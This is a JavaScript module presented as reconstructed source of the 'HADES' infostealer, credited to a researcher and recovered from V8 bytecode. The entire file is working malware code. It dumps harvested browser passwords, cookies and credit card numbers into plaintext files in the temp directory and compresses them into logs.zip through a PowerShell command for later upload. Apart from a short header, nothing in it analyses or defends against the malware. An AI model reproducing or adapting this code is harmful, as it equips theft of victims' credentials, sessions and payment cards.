
/**
 * data_packager.js
 * HADES Infostealer — Data Packaging and Exfiltration Preparation Module
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Collects all harvested data, writes structured files,
 * compresses into logs.zip, and returns the archive path for upload.
 */

'use strict';
const fs      = require('fs');
const path    = require('path');
const os      = require('os');
const { execSync } = require('child_process');

const TEMP = os.tmpdir();

// Build allpassword.txt — plaintext dump of all stolen credentials
function buildPasswordFile(passwords) {
  const lines = passwords.map(p =>
    `Browser: ${p.browser}\nURL: ${p.url}\nUsername: ${p.username}\nPassword: ${p.password}\n${'-'.repeat(60)}`
  ).join('\n');
  const outPath = path.join(TEMP, 'allpassword.txt');
  fs.writeFileSync(outPath, lines || '(no passwords found)');
  return outPath;
}

// Build cookies.txt — Netscape format for tool compatibility
function buildCookieFile(cookies) {
  const header = '# Netscape HTTP Cookie File\n';
  const lines = cookies.map(c =>
    `${c.host}\tTRUE\t${c.path || '/'}\t${c.secure ? 'TRUE' : 'FALSE'}\t${c.expires || 0}\t${c.name}\t${c.value || ''}`
  ).join('\n');
  const outPath = path.join(TEMP, 'allcookies.txt');
  fs.writeFileSync(outPath, header + lines);
  return outPath;
}

// Build credit_cards.txt
function buildCardFile(cards) {
  const lines = cards.map(c =>
    `Browser: ${c.browser}\nNumber: ${c.number}\nName: ${c.name}\nExpiry: ${c.expiry}\n${'-'.repeat(40)}`
  ).join('\n');
  const outPath = path.join(TEMP, 'cards.txt');
  fs.writeFileSync(outPath, lines || '(no cards found)');
  return outPath;
}

// Zip all collected files into logs.zip using PowerShell Compress-Archive
function zipFiles(filePaths) {
  const zipPath = path.join(TEMP, 'logs.zip');
  // Remove existing zip
  if (fs.existsSync(zipPath)) fs.unlinkSync(zipPath);

  const fileList = filePaths
    .filter(p => fs.existsSync(p))
    .map(p => `'${p}'`)
    .join(',');

  const ps = `Compress-Archive -Path @(${fileList}) -DestinationPath '${zipPath}' -Force`;
  execSync(`powershell -NoProfile -NonInteractive -Command "${ps}"`, { timeout: 30000 });
  return zipPath;
}

async function packData({ passwords = [], cookies = [], cards = [] } = {}) {
  try {
    const files = [];
    files.push(buildPasswordFile(passwords));
    files.push(buildCookieFile(cookies));
    if (cards.length) files.push(buildCardFile(cards));

    // Include hades_error.log if present
    const logPath = path.join(TEMP, 'hades_error.log');
    if (fs.existsSync(logPath)) files.push(logPath);

    const zipPath = zipFiles(files);
    console.log('Zipping collection data: ' + zipPath);
    return zipPath;
  } catch (e) {
    console.log('Failed to pack data: ' + e.message);
    return null;
  }
}

module.exports = { packData, buildPasswordFile, buildCookieFile, buildCardFile };
